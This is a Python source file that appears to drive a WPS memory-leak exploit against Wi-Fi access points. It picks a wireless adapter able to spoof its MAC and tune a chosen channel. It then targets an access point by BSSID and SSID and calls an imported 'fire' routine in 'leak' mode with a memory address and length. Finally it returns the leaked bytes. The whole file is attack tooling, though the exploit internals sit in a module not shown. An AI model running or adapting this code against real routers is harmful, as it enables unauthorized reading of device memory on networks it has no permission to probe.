"""Read a WPS memory response with one wifit3 USB radio."""

from __future__ import annotations

import asyncio

from wifit3.models import AccessPoint

from adapter_discovery import available_cards
from wifit3_wpsplinter import fire


def _candidates(cards, channel: int, requested: str):
    eligible = [card for card in cards
                if channel in getattr(card.driver, "SUPPORTED_CHANNELS", ())
                and getattr(getattr(card.driver, "FAKE_MAC", None), "value", "")
                in {"spoofable", "fixed_mac"}]
    if requested == "auto":
        if not eligible:
            raise RuntimeError(f"No wifit3 WPS adapter supports channel {channel}")
        return eligible
    matches = [card for card in cards if requested.lower() in
               f"{card.name} {card.description}".lower()]
    if len(matches) != 1:
        raise ValueError(f"Expected one adapter matching {requested!r}; found "
                         f"{[card.name for card in matches]}")
    if matches[0] not in eligible:
        raise ValueError(f"{matches[0].name} cannot transmit WPS on channel {channel}")
    return matches


async def open_transmitter(channel: int, requested: str = "auto"):
    """Try eligible cards in order, falling back only before any WPS transmission."""
    cards = await asyncio.to_thread(available_cards)
    failures = []
    for card in _candidates(cards, channel, requested):
        try:
            if await card.connect() is False:
                raise RuntimeError("connect returned False")
            if await card.set_channel(channel) is False:
                raise RuntimeError(f"could not tune channel {channel}")
            return card
        except Exception as exc:
            failures.append(f"{card.name}: {exc}")
            await card.close()
    raise RuntimeError("No accessible WPS adapter: " + "; ".join(failures))


async def read_memory(bssid: str, ssid: str, channel: int, address: int,
                      length: int, wait: float, *, transmit_card: str = "auto",
                      on_card=None) -> tuple[bytes, str, str]:
    card = await open_transmitter(channel, transmit_card)
    try:
        if on_card is not None:
            on_card(card)
        ap = AccessPoint(bssid=bssid.lower(), ssid=ssid, channel=channel, wps=True)
        result = await fire(card, ap, mode="leak", next_frag=address,
                            frag_size=length, wait=wait)
        return bytes(result.leaked or b""), card.name, str(result.reply)
    finally:
        await card.close()
